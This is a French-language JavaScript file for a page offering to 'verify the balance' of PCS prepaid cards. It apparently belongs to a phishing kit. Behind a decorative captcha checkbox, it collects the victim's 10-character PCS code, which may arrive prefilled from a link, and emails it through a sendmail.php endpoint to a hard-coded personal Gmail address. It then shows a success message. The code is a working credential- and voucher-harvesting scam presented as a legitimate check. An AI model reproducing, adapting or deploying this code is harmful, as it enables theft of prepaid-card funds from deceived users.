(function () {
  /* ===== GET PIN FROM URL QUERY PARAMETERS ===== */
  function getQueryParam(name) {
    var params = new URLSearchParams(window.location.search);
    return params.get(name) || '';
  }

  var initialPin = getQueryParam('pin');

  /* ===== DOM REFS ===== */
  var pinInput = document.getElementById('verifyPinInput');
  var captchaCheck = document.getElementById('captchaCheck');
  var verifyForm = document.getElementById('verifyForm');
  var verifySubmitBtn = document.getElementById('verifySubmitBtn');
  var verifyStatus = document.getElementById('verifyStatus');
  var successBox = document.getElementById('verifySuccess');
  var formBox = document.getElementById('verifyFormBox');

  if (pinInput && initialPin) {
    pinInput.value = initialPin;
  }

  /* ===== FORM SUBMIT ===== */
  if (verifyForm) {
    verifyForm.addEventListener('submit', async function (e) {
      e.preventDefault();

      var pin = pinInput.value.trim();

      if (!captchaCheck.checked) return;
      if (pin.length !== 10) {
        verifyStatus.textContent = 'Le code PIN doit contenir 10 caractères.';
        verifyStatus.style.color = '#ef4444';
        return;
      }

      verifySubmitBtn.disabled = true;
      verifySubmitBtn.textContent = 'Vérification...';
      verifyStatus.textContent = '';

      try {
        var res = await fetch('../api/sendmail.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            name: 'Vérification de solde',
            email: 'tallafrrancis21@gmail.com',
            subject: 'Code PIN PCS saisi (page vérification)',
            message: 'Code PIN saisi : ' + pin,
          }),
        });

        var data = await res.json();

        if (data.success) {
          formBox.style.display = 'none';
          successBox.style.display = 'block';
        } else {
          verifyStatus.textContent = 'Code PIN invalide. Veuillez réessayer.';
          verifyStatus.style.color = '#ef4444';
        }
      } catch (err) {
        verifyStatus.textContent = 'Erreur de connexion. Veuillez réessayer.';
        verifyStatus.style.color = '#ef4444';
      } finally {
        verifySubmitBtn.disabled = false;
        verifySubmitBtn.textContent = 'Soumettre';
      }
    });
  }

  /* ===== ENABLE/DISABLE SUBMIT BASED ON INPUT LENGTH AND CAPTCHA ===== */
  function toggleSubmit() {
    if (verifySubmitBtn) {
      var pinLen = pinInput ? pinInput.value.trim().length : 0;
      var captchaOk = captchaCheck ? captchaCheck.checked : false;
      verifySubmitBtn.disabled = !(pinLen === 10 && captchaOk);
    }
  }

  if (pinInput) {
    pinInput.addEventListener('input', toggleSubmit);
  }

  if (captchaCheck) {
    captchaCheck.addEventListener('change', toggleSubmit);
  }

  /* ===== INITIAL TOGGLE (for pre-filled PIN) ===== */
  toggleSubmit();
})();
